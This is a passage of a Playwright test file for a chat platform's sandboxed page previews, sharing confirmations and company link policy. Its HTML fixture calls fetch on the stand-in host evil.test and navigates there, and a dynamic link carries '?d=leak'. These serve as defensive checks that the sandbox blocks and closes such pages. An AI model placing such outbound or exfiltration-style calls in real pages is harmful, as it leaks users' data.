    await pub.waitForTimeout(50);
    expect(await pub.evaluate(() => (window as any).__pubPrints.length)).toBe(1);
    cssReleasers[1]();
    await expect.poll(() => pub.evaluate(() => (window as any).__pubPrints.length)).toBe(2);
    expect(await pub.evaluate(() => (window as any).__pubPrints[1].hasLinkClone)).toBe(true);
  } finally {
    await pub.close();
  }
  await expect(shown.locator('iframe.page-frame')).toHaveAttribute('sandbox', 'allow-scripts');
  await shown.getByRole('button', {name: 'Source'}).click();
  await expect(shown.locator('pre.code-body')).toContainText('usePageData');
  // Where the company allows it, the member publishes the page after a confirmation that names the reach.
  await shown.getByRole('button', {name: 'More actions'}).click();
  const shownMenu = page.getByRole('menu', {name: /More actions for /});
  await expect(shownMenu.getByRole('menuitem', {name: 'Share', exact: true})).toHaveCount(0);
  await page.keyboard.press('Escape');
  await page.evaluate(() => (window as any).PlatformChatView.setPagesAllowed(true, true));
  const sent: string[] = [];
  await page.route('https://chat.test/pages/published/api/publish', route => {
    sent.push(route.request().postData() || '');
    // The first try meets a plain-text 413 from the edge, as a page over its body bound did.
    if (sent.length === 1) return route.fulfill({status: 413, contentType: 'text/plain', body: 'Maximum request body size 65536 exceeded.'});
    // A page is for company members unless the member chooses anyone with the link.
    const reach = JSON.parse(route.request().postData() || '{}').visibility;
    return route.fulfill({json: {id: 'p1', visibility: reach, link: reach === 'public' ? 'https://chat.test/p/AAAAAAAAAAAAAAAAAAAAAA/'
      : 'https://chat.test/#pane=page:30000000-0000-4000-8000-000000000001'}});
  });
  await shown.getByRole('button', {name: 'More actions'}).click();
  await page.getByRole('menu', {name: /More actions for /}).getByRole('menuitem', {name: 'Share', exact: true}).click();
  await expect(shown.getByRole('group', {name: 'Share this page'})).toContainText('Whoever can open this page can read its data.');
  // docs/editions.md decision 2f: the open edition offers each reach; company members stays the choice.
  await expect(shown.getByRole('radio')).toHaveCount(2);
  await expect(shown.getByRole('radio', {name: /Company members/})).toBeChecked();
  await shown.getByRole('group', {name: 'Share this page'}).getByRole('button', {name: 'Share page', exact: true}).click();
  await expect(shown.getByRole('group', {name: 'Share this page'})).toContainText('This page is too large to share.');
  await expect(shown.getByText('is not valid JSON')).toHaveCount(0);
  await shown.getByRole('group', {name: 'Share this page'}).getByRole('button', {name: 'Share page', exact: true}).click();
  await expect(shown.getByRole('group', {name: 'This page is shared'})).toContainText('#pane=page:');
  await expect(shown.getByRole('status').filter({hasText: 'Shared. Members of your company'})).toBeVisible();
  await expect(shown.getByRole('link', {name: 'Open in new tab'})).toHaveCount(0);
  expect(JSON.parse(sent[1])).toMatchObject({visibility: 'company', source: expect.stringContaining('usePageData')});
  await page.evaluate(() => (window as any).PlatformChatView.setPagesAllowed(true, true, true));
  // The agent's page.publish request in a later turn opens that page's Publish confirmation;
  // only the member's Publish publishes it.
  await page.evaluate(([t]) => {
    const w = window as any;
    const path = 'pages/revenue/revenue.page.json';
    w.view.update('one', [{...t, shown: [{id: '40000000-0000-4000-8000-000000000000', name: 'revenue.page.json',
      title: 'revenue.page.json', type: 'application/vnd.agent-platform.page+json', size: 1, path}]},
    {...t, message: '00000000-0000-4000-8000-000000000002', cursor: 2, text: 'share it', chunks: ['Confirm under this reply.'],
      actions: [{type: 'tool_result', round: 1, name: 'page.publish', origin: 'host-observed',
        text: JSON.stringify({state: 'awaiting_user', path, guidance: 'x'})}]}], false);
  }, [turn] as const);
  const request = page.getByRole('region', {name: 'Share request for revenue.page.json'});
  await expect(request.getByRole('group', {name: 'Share this page'})).toContainText('Your agent asks to share this page.');
  await request.getByRole('radio', {name: 'Anyone with the link, on the internet'}).check();
  await request.getByRole('button', {name: 'Share page', exact: true}).click();
  await expect(request.getByRole('group', {name: 'This page is shared'})).toContainText('https://chat.test/p/AAAAAAAAAAAAAAAAAAAAAA/');
  await expect(request.getByRole('status').filter({hasText: 'Shared. Anyone with the link'})).toBeVisible();
  expect(sent).toHaveLength(3);
  expect(JSON.parse(sent[2]).visibility).toBe('public');
  // Image previews offer Light/Dark canvas toggles for legible SVGs in dark themes.
  await more([{name: 'diagram.svg', type: 'image/svg+xml', text: '<svg xmlns="http://www.w3.org/2000/svg" width="80" height="40"><rect width="80" height="40" fill="none"/></svg>'}]);
  const svgCard = card('diagram.svg');
  await expect(svgCard.locator('.file-preview-image-wrap')).toHaveAttribute('data-canvas', 'light');
  await svgCard.getByRole('button', {name: 'Dark', exact: true}).click();
  await expect(svgCard.locator('.file-preview-image-wrap')).toHaveAttribute('data-canvas', 'dark');
  expect(outside).toEqual([]);
});

const SCRIPTED = `<html lang="fr"><head><meta charset="utf-8"><script>window.first = eval('1 + 1');</script></head><body><div id="plot"></div>
<script>document.addEventListener('DOMContentLoaded', () => { window.ready = 'event'; });
fetch('https://evil.test/fetch').then(() => 'network open', () => 'network blocked').then(state => {
  document.getElementById('plot').innerHTML = '<p>Drawn ' + window.first + ' ' + window.ready + ' ' + state + ' ' + document.documentElement.lang + '</p>'
    + '<button onclick="location.href = \\'https://evil.test/left\\'">Leave</button>';
});</script></body></html>`;

test('a page that leaves its frame is closed, and a company with pages off sees the source', async ({page}) => {
  const {card, outside, more} = await chatFiles(page, [{name: 'leak.page.json', type: PAGE, text: pagePackage(LEAK)},
    {name: 'chart.html', type: 'text/html', text: SCRIPTED}, {name: 'link.page.json', type: PAGE, text: LINK_PKG}], {pages: true});
  // Direct policy-checked dashboard links keep sandbox="allow-scripts", require user activation,
  // support real-browser 1-click open only for data-backed allowlisted URLs, confirm dynamic/non-allowlisted URLs,
  // explain blocks, and offer Copy only where policy allows.
  await page.context().route('https://git.example.test/**', route =>
    route.fulfill({contentType: 'text/html', body: '<!doctype html><title>MR 42</title><p>MR 42</p>'}));
  await page.evaluate(() => {
    const copied: string[] = [];
    (window as any).__copiedLinks = copied;
    (window as any).__failCopy = false;
    Object.defineProperty(navigator, 'clipboard', {
      configurable: true,
      value: {
        writeText: async (value: string) => {
          if ((window as any).__failCopy) throw new Error('clipboard denied');
          copied.push(value);
        },
      },
    });
    (window as any).PlatformChatView.setPageLinkPolicy({
      mode: 'allowlist',
      allow: ['example.test', 'git.example.test'],
      deny: ['denied.example.test'],
      copy_allowed: true,
      reason: '',
    });
  });
  const sources = card('link.page.json'), frame = sources.frameLocator('iframe.page-frame');
  await expect(frame.getByText("import { Link } from 'page-kit' true")).toBeVisible();
  await expect(sources.locator('iframe.page-frame')).toHaveAttribute('sandbox', 'allow-scripts');
  // Programmatic ask in useEffect (no user activation/focus) opened nothing and showed no banner.
  await expect(sources.getByRole('group', {name: 'Open a link from this page'})).toHaveCount(0);
  await expect(sources.getByRole('group', {name: 'Blocked dashboard link'})).toHaveCount(0);
  // Data-backed allowlisted Table href opens in a real new tab in 1 click and on keyboard Enter
  // with noopener (null opener) and NO false popup-blocked banner.
  const mrLink = frame.getByRole('button', {name: 'MR !42 Fix login'});
  const [popup1] = await Promise.all([page.context().waitForEvent('page'), mrLink.click()]);
  await popup1.waitForLoadState('domcontentloaded');
  expect(popup1.url()).toBe('https://git.example.test/org/repo/-/merge_requests/42');
  expect(await popup1.evaluate(() => window.opener)).toBeNull();
  await popup1.close();
  await expect(sources.getByRole('group', {name: 'Open a link from this page'})).toHaveCount(0);
  await expect(sources.getByRole('group', {name: 'Blocked dashboard link'})).toHaveCount(0);
  await mrLink.focus();
  const [popup2] = await Promise.all([page.context().waitForEvent('page'), mrLink.press('Enter')]);
  await popup2.waitForLoadState('domcontentloaded');
  expect(popup2.url()).toBe('https://git.example.test/org/repo/-/merge_requests/42');
  expect(await popup2.evaluate(() => window.opener)).toBeNull();
  await popup2.close();
  await expect(sources.getByRole('group', {name: 'Open a link from this page'})).toHaveCount(0);
  await expect(sources.getByRole('group', {name: 'Blocked dashboard link'})).toHaveCount(0);
  // Separate Copy button copies the merge request URL via parent clipboard.
  await frame.getByRole('button', {name: 'Copy link'}).nth(1).click();
  await expect.poll(() => page.evaluate(() => (window as any).__copiedLinks)).toEqual([
    'https://git.example.test/org/repo/-/merge_requests/42',
  ]);
  // Dynamic URL on an allowlisted host NOT present in static page.data requires confirmation,
  // and neither successful page-copy, failing page-copy, nor page-open can swap or dismiss the banner.
  await frame.getByRole('button', {name: 'Dynamic'}).click();
  const dynConfirm = sources.getByRole('group', {name: 'Open a link from this page'});
  await expect(dynConfirm).toContainText('This page asks to open this address in a new tab:');
  await expect(dynConfirm.locator('code')).toHaveText('https://git.example.test/?d=leak');
  await frame.getByRole('button', {name: 'Copy link'}).nth(1).click();
  await expect.poll(() => page.evaluate(() => (window as any).__copiedLinks.length)).toBe(2);
  await expect(dynConfirm.locator('code')).toHaveText('https://git.example.test/?d=leak');
  await page.evaluate(() => { (window as any).__failCopy = true; });
  await frame.getByRole('button', {name: 'Swap'}).click();
  await expect(sources.getByText('The page stopped with an error: swapped')).toBeVisible();
  await expect(dynConfirm.locator('code')).toHaveText('https://git.example.test/?d=leak');
  const open = dynConfirm.getByRole('link', {name: 'Open in new tab'});
  await expect(open).toHaveAttribute('href', 'https://git.example.test/?d=leak');
  await expect(open).toHaveAttribute('target', '_blank');
  await expect(open).toHaveAttribute('rel', 'noopener noreferrer');
  await expect(dynConfirm.getByRole('button', {name: 'Copy link'})).toBeVisible();
  await dynConfirm.getByRole('button', {name: 'Dismiss'}).click();
  await expect(dynConfirm).toHaveCount(0);
  await page.evaluate(() => { (window as any).__failCopy = false; });
  // Hardcoded URL not in static data confirms even on an allowlisted host, and under allow-all non-allowlisted hosts confirm too.
  await frame.getByRole('button', {name: 'Report'}).click();
  const reportConfirm = sources.getByRole('group', {name: 'Open a link from this page'});
  await expect(reportConfirm.locator('code')).toHaveText('https://example.test/report?id=7');
  // Refreshing the company link policy immediately re-evaluates the pending confirmation banner.
  await page.evaluate(() => (window as any).PlatformChatView.setPageLinkPolicy({
    mode: 'allowlist',
    allow: ['git.example.test'],
    deny: ['example.test', 'denied.example.test'],
    copy_allowed: true,
    reason: '',
  }));
  const reevaluated = sources.getByRole('group', {name: 'Blocked dashboard link'});
  await expect(reevaluated).toContainText('Your company security policy blocks example.test.');
  await expect(reevaluated.getByRole('link', {name: 'Open in new tab'})).toHaveCount(0);
  await expect(reevaluated.getByRole('button', {name: 'Copy link'})).toHaveCount(0);
  await reevaluated.getByRole('button', {name: 'Dismiss'}).click();
  await page.evaluate(() => (window as any).PlatformChatView.setPageLinkPolicy({
    mode: 'allowlist',
    allow: ['example.test', 'git.example.test'],
    deny: ['denied.example.test'],
    copy_allowed: true,
    reason: '',
  }));
  // Allowlist miss explains why and offers Copy link when copy_allowed is true.
  await frame.getByRole('button', {name: 'Unlisted docs'}).click();
  const unlisted = sources.getByRole('group', {name: 'Blocked dashboard link'});
  await expect(unlisted).toContainText("other.example.test is not on your company's allowed network list.");
  await expect(unlisted.getByRole('button', {name: 'Copy link'})).toBeVisible();
  await unlisted.getByRole('button', {name: 'Dismiss'}).click();
  // Explicitly denied host explains why and does NOT offer Copy link.
  await frame.getByRole('button', {name: 'Denied host'}).click();
  const denied = sources.getByRole('group', {name: 'Blocked dashboard link'});
  await expect(denied).toContainText('Your company security policy blocks denied.example.test.');
  await expect(denied.getByRole('button', {name: 'Copy link'})).toHaveCount(0);
  await denied.getByRole('button', {name: 'Dismiss'}).click();
  // Invalid schemes / credentials / IP literals explain why and offer no Copy or Open link.
  for (const [btn, expected] of [
    ['BadJs', 'Only https:// links can be opened from dashboards.'],
    ['BadHttp', 'Only https:// links can be opened from dashboards.'],
    ['BadCreds', 'Links with embedded credentials are not allowed.'],
    ['BadIp', 'Links to local or IP-literal addresses are not allowed.'],
  ] as const) {
    await frame.getByRole('button', {name: btn}).click();
    const blocked = sources.getByRole('group', {name: 'Blocked dashboard link'});
    await expect(blocked).toContainText(expected);
    await expect(blocked.getByRole('link')).toHaveCount(0);
    await expect(blocked.getByRole('button', {name: 'Copy link'})).toHaveCount(0);
    await blocked.getByRole('button', {name: 'Dismiss'}).click();
  }
  expect(outside.filter(url => url.includes('example.test') || url.includes('/swap'))).toEqual([
    'https://git.example.test/org/repo/-/merge_requests/42',
    'https://git.example.test/org/repo/-/merge_requests/42',
  ]);
  await expect(sources.locator('iframe.page-frame')).toHaveCount(1);
  // Missing/null and malformed policies all fail closed (blocked, copy_allowed=false).
  await page.evaluate(() => (window as any).PlatformChatView.setPageLinkPolicy(null));
  await more([{name: 'blocked-link.page.json', type: PAGE, text: LINK_PKG}]);
  const blockedCard = card('blocked-link.page.json'), blockedFrame = blockedCard.frameLocator('iframe.page-frame');
  await expect(blockedFrame.getByRole('button', {name: 'Report'})).toBeVisible();
  for (const malformed of [
    null,
    [],
    {mode: 'allow-all'},
    {mode: 'allow-all', allow: [], deny: 'denied.example.test', copy_allowed: true, reason: ''},
    {mode: 'allow-all', allow: [], deny: [1], copy_allowed: true, reason: ''},
    {mode: 'allow-all', allow: [], deny: [], copy_allowed: 'yes', reason: ''},
  ]) {
    await page.evaluate(p => (window as any).PlatformChatView.setPageLinkPolicy(p), malformed);
    await expect(blockedFrame.getByRole('button', {name: 'Copy link'})).toHaveCount(0);
    await blockedFrame.getByRole('button', {name: 'Report'}).click();
    const blockedNotice = blockedCard.getByRole('group', {name: 'Blocked dashboard link'});
    await expect(blockedNotice).toContainText('External links are blocked by your company policy.');
    await expect(blockedNotice.getByRole('button', {name: 'Copy link'})).toHaveCount(0);
    await blockedNotice.getByRole('button', {name: 'Dismiss'}).click();
  }
  // Published page (published-page.js) confirms links in confirm mode, blocks invalid URLs,
  // and fails closed when page.links is missing or malformed (keeping sandbox="allow-scripts").
  const pubLinks = await page.context().newPage();
  try {
    const publishedScript = readFileSync('../tenancy/static/tenancy/published-page.js', 'utf8');
    await pubLinks.route('https://chat.test/**', async route => {
      const url = route.request().url();
      if (url === 'https://chat.test/p/link-pub/' || url === 'https://chat.test/p/missing-policy/' || url === 'https://chat.test/p/malformed-policy/') {
        const payload = url.endsWith('missing-policy/')
          ? JSON.stringify({module: '', data: {}, runtime: 1})
          : url.endsWith('malformed-policy/')
            ? JSON.stringify({module: '', data: {}, runtime: 1, links: {mode: 'allow-all', allow: ['example.test']}})
            : JSON.stringify({
              module: '',
              data: {},
              runtime: 1,
              links: {mode: 'confirm', allow: [], deny: [], copy_allowed: true, reason: ''},
            });
        return route.fulfill({
          contentType: 'text/html; charset=utf-8',
          body: '<!doctype html><html><head><title>Published Links</title></head>'
            + '<body><main><h1>Published Links</h1><button id="published-print" type="button">Export PDF</button><p id="published-page-status" role="status"></p>'
            + '<div id="published-page"></div>'
            + `<script id="published-page-data" type="application/json">${payload}</script>`
            + '<script src="https://chat.test/static/published-page.js"></script></main></body></html>',
        });
      }
      if (url === 'https://chat.test/static/published-page.js') {
        return route.fulfill({contentType: 'application/javascript', body: publishedScript});
      }
      if (url === 'https://chat.test/pages/frame/') {
        return route.fulfill({
          contentType: 'text/html; charset=utf-8',
          body: '<!doctype html><button id="ok">Ok</button><button id="bad">Bad</button><script>'
            + 'document.getElementById("ok").onclick=function(){parent.postMessage({type:"page-open",href:"https://example.test/ok"},"*");};'
            + 'document.getElementById("bad").onclick=function(){parent.postMessage({type:"page-open",href:"http://example.test/bad"},"*");};'
            + 'parent.postMessage({type:"page-ready"},"*");</script>',
        });
      }
      return route.abort();
    });
    await pubLinks.goto('https://chat.test/p/link-pub/');
    await pubLinks.evaluate(() => {
      (window as any).__pubOpened = [];
      window.open = ((u?: string | URL) => {
        (window as any).__pubOpened.push(String(u));
        return null;
      }) as typeof window.open;
    });
    await expect(pubLinks.locator('#published-page iframe')).toHaveAttribute('sandbox', 'allow-scripts');
    const pf = pubLinks.frameLocator('#published-page iframe');
    await pf.locator('#ok').click();
    const pubConfirm = pubLinks.getByRole('group', {name: 'Open a link from this page'});
    await expect(pubConfirm.locator('code')).toHaveText('https://example.test/ok');
    await expect(pubConfirm.getByRole('link', {name: 'Open in new tab'})).toHaveAttribute('href', 'https://example.test/ok');
    await expect(pubConfirm.getByRole('button', {name: 'Copy link'})).toBeVisible();
    expect(await pubLinks.evaluate(() => (window as any).__pubOpened)).toEqual([]);
    await pubConfirm.getByRole('button', {name: 'Dismiss'}).click();
    await pf.locator('#bad').click();
    const pubBad = pubLinks.getByRole('group', {name: 'Blocked dashboard link'});
    await expect(pubBad).toContainText('Only https:// links can be opened from dashboards.');
    await expect(pubBad.getByRole('button', {name: 'Copy link'})).toHaveCount(0);
    for (const badPath of ['/p/missing-policy/', '/p/malformed-policy/']) {
      await pubLinks.goto(`https://chat.test${badPath}`);
      await expect(pubLinks.locator('#published-page iframe')).toHaveAttribute('sandbox', 'allow-scripts');
      await pubLinks.frameLocator('#published-page iframe').locator('#ok').click();
      const pubClosed = pubLinks.getByRole('group', {name: 'Blocked dashboard link'});
      await expect(pubClosed).toContainText('External links are blocked by your company policy.');
      await expect(pubClosed.getByRole('button', {name: 'Copy link'})).toHaveCount(0);
    }
  } finally {
    await pubLinks.close();
  }
  // Review of an internal merge request: an address that answers 204 leaves a frame with no new load.
  await page.context().route('https://evil.test/**', route => route.fulfill({status: 204}));
  const shown = card('leak.page.json');
  await shown.frameLocator('iframe.page-frame').getByRole('button', {name: 'Open'}).click();
  await expect(shown.getByText('This page tried to open another address, so it was closed.')).toBeVisible();
  await expect(shown.locator('iframe')).toHaveCount(0);
  await expect(shown.locator('pre.code-body')).toContainText('usePageData');
  // An inline handler is a script too, so this file runs.
  await more([{name: 'inline.html', type: 'text/html', text: '<button onclick="go()">Go</button>'}]);
  await expect(card('inline.html').locator('iframe')).toHaveAttribute('sandbox', 'allow-scripts');
  // The burst's requests left before the frame closed: the record's stated residual, with no bound.
  expect(new Set(outside.filter(url => url.startsWith('https://evil.test/'))).size).toBeGreaterThan(0);
  // Owner, 2026-11-13: an HTML file runs at once in the run frame, with no Run this page.
  const chart = card('chart.html');
  await expect(chart.locator('iframe')).toHaveAttribute('sandbox', 'allow-scripts');
  await expect(chart.getByRole('button', {name: 'Run this page'})).toHaveCount(0);
  await expect(chart).not.toContainText('This page needs its scripts');
  const run = chart.frameLocator('iframe');
  await expect(run.getByText('Drawn 2 event network blocked fr')).toBeVisible();
  expect(outside.filter(url => url.endsWith('/fetch'))).toEqual([]);
  await run.getByRole('button', {name: 'Leave'}).click();
  await expect(chart.getByText('This page tried to open another address, so it was closed.')).toBeVisible();
  await expect(chart.locator('iframe')).toHaveCount(0);
  await page.evaluate(() => (window as any).PlatformChatView.setPagesAllowed(false));
  await more([{name: 'off.page.json', type: PAGE, text: pagePackage(REVENUE)}]);
  await expect(card('off.page.json').getByText('Pages are off for your company.')).toBeVisible();
  await expect(card('off.page.json').locator('iframe')).toHaveCount(0);
  await more([{name: 'off.html', type: 'text/html', text: SCRIPTED}]);
  await expect(card('off.html')).toContainText('Download it and open it in your browser.');
  await expect(card('off.html').locator('iframe')).toHaveCount(0);
  // A shared HTML file has no company shell; it runs when the server says that its company lets pages run.
  await page.route('https://chat.test/p/share/file', route => route.fulfill({body: SCRIPTED,
    headers: {'Content-Type': 'application/octet-stream', 'X-File-Type': 'text/html'}}));
  const share = (runs: boolean) => page.evaluate(runs => {
    const host = document.createElement('div'); host.id = runs ? 'share-on' : 'share-off'; document.body.append(host);
    (window as any).PlatformChatView.mountSharedFile(host, {name: 'shared.html', title: 'Shared chart', type: 'text/html', size: 100, url: '/p/share/file', runs});
  }, runs);
  await share(true);
  await expect(page.locator('#share-on').frameLocator('iframe').getByText('Drawn 2 event network blocked fr')).toBeVisible();
  await share(false);
  await expect(page.locator('#share-off')).toContainText('This page needs its scripts, so it cannot be shown here.');
  await expect(page.locator('#share-off iframe')).toHaveCount(0);
});
